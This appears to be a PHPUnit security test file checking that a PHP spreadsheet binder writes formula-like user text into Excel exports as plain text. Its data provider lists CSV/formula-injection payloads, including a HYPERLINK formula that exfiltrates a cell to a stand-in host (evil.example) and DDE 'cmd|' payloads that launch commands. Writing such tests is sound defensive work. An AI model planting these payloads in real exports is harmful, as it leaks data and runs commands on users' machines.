<?php

namespace Tests\Unit\Security;

use App\Support\SafeSpreadsheetBinder;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Group;
use PHPUnit\Framework\TestCase;

// ══════════════════════════════════════════════════════════════════
//  FinVero NBFS — SECURITY: formula injection in Excel exports
//  Location: tests/Unit/Security/SpreadsheetFormulaSecurityTest.php
//
//  A study / expense / customer name that starts with "=" must come out of
//  an export as text, never as a working formula.
// ══════════════════════════════════════════════════════════════════
#[Group('security')]
class SpreadsheetFormulaSecurityTest extends TestCase
{
    public static function dangerousText(): array
    {
        return [
            'hyperlink'       => ['=HYPERLINK("https://evil.example/?x="&A1,"Click")'],
            'sum'             => ['=SUM(A1:A9)'],
            'command'         => ['=cmd|\' /C calc\'!A0'],
            'at sign'         => ['@SUM(1+1)'],
            'plus formula'    => ['+SUM(1,2)'],
            'minus formula'   => ['-2+3+cmd|\' /C calc\'!A0'],
            'tab first'       => ["\t=1+1"],
        ];
    }

    #[DataProvider('dangerousText')]
    public function test_dangerous_text_is_recognised(string $text): void
    {
        $this->assertTrue(SafeSpreadsheetBinder::looksLikeFormula($text));
    }

    #[DataProvider('dangerousText')]
    public function test_dangerous_text_is_written_as_text_not_as_a_formula(string $text): void
    {
        $this->bind();

        $sheet = (new \PhpOffice\PhpSpreadsheet\Spreadsheet())->getActiveSheet();
        $sheet->setCellValue('A1', $text);

        $this->assertSame('s', $sheet->getCell('A1')->getDataType(), 'Written as a formula: '.$text);
        $this->assertSame($text, $sheet->getCell('A1')->getValue());
    }

    public function test_ordinary_values_are_untouched(): void
    {
        $this->bind();
        $sheet = (new \PhpOffice\PhpSpreadsheet\Spreadsheet())->getActiveSheet();

        $sheet->setCellValue('A1', 12345.67);
        $sheet->setCellValue('A2', '-5');
        $sheet->setCellValue('A3', '+12.5');
        $sheet->setCellValue('A4', 'Leasing portfolio');
        $sheet->setCellValue('A5', 'مرحبا');

        $this->assertSame('n', $sheet->getCell('A1')->getDataType());
        $this->assertSame('n', $sheet->getCell('A2')->getDataType());
        $this->assertSame('n', $sheet->getCell('A3')->getDataType());
        $this->assertSame('s', $sheet->getCell('A4')->getDataType());
        $this->assertSame('s', $sheet->getCell('A5')->getDataType());
    }

    public function test_empty_and_non_text_values_are_not_flagged(): void
    {
        foreach ([null, '', 0, 12.5, true] as $value) {
            $this->assertFalse(SafeSpreadsheetBinder::looksLikeFormula($value));
        }
    }

    private function bind(): void
    {
        \PhpOffice\PhpSpreadsheet\Cell\Cell::setValueBinder(new SafeSpreadsheetBinder());
    }
}
